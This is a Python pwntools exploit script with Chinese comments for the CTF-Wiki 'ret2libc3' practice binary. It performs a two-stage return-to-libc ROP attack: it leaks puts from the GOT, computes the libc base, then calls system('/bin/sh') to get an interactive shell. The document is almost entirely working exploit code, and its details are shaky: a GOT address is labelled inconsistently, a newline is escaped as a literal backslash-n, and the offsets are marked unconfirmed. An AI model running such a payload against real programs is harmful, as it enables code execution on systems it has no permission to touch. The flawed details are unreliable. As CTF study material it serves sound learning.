#!/usr/bin/env python3
"""
ret2libc3 — 无 system，需泄漏 libc 基址
========================================
程序：CTF-Wiki 提供的 ret2libc3（32 位 i386 ELF）

关键：程序**没有导入 system**，只有 puts/printf 等函数
     且 .rodata 中也没有 "/bin/sh" 字符串

利用思路（两阶段 ROP）：
  阶段 1：泄漏 libc 基址
    - 调用 puts@PLT(puts_got)，泄漏 puts 在内存中的真实地址
    - 返回到 main，重新触发栈溢出
  
  阶段 2：调用 libc 中的 system
    - 根据泄漏的 puts 地址计算 libc 基址
    - 计算 system 和 "/bin/sh" 的真实地址
    - 构造 system("/bin/sh") 调用

实际分析结果（macOS ELF 解析）：
  - puts@PLT   = 0x8048460
  - printf@PLT = 0x8048430
  - __libc_start_main@GOT = 0x804a018 (或用 puts_got)
  - main       = 0x8048618

注意：需要知道目标环境的 libc 版本，才能计算偏移
"""

from pwn import *

BINARY = './binaries/ret2libc3'

def exploit(debug=False):
    # 实际地址
    puts_plt = 0x8048460
    main_addr = 0x8048618
    puts_got = 0x804a018  # puts 的 GOT 表项（需 objdump 或 readelf 确认）
    
    # 偏移量（待 GDB 确认）
    offset = 0x68
    
    if debug:
        p = gdb.debug(BINARY, 'b main\ncontinue')
    else:
        p = process(BINARY)
    
    # === 阶段 1：泄漏 libc ===
    payload1 = flat(
        b'A' * offset,
        puts_plt,
        main_addr,      # puts 返回后重新回到 main
        puts_got        # puts 的参数：打印 puts@GOT 的内容
    )
    
    p.sendline(payload1)
    p.recvuntil(b'\\n')
    leaked_puts = u32(p.recv(4))
    log.info(f"Leaked puts addr: {hex(leaked_puts)}")
    
    # === 计算 libc 基址 ===
    # 需要知道 libc 版本中 puts 的偏移
    # 示例：libc6_2.27-3ubuntu1_i386.so 中 puts 偏移 0x067700
    libc_base = leaked_puts - 0x067700  # 需根据实际 libc 调整
    system_addr = libc_base + 0x03cd10  # system 偏移
    binsh_addr = libc_base + 0x17b8cf   # "/bin/sh" 偏移
    
    log.info(f"libc base: {hex(libc_base)}")
    log.info(f"system:    {hex(system_addr)}")
    log.info(f"/bin/sh:   {hex(binsh_addr)}")
    
    # === 阶段 2：调用 system ===
    payload2 = flat(
        b'A' * offset,
        system_addr,
        0xdeadbeef,
        binsh_addr
    )
    
    p.sendline(payload2)
    p.interactive()

if __name__ == '__main__':
    import sys
    exploit(debug=('--debug' in sys.argv))
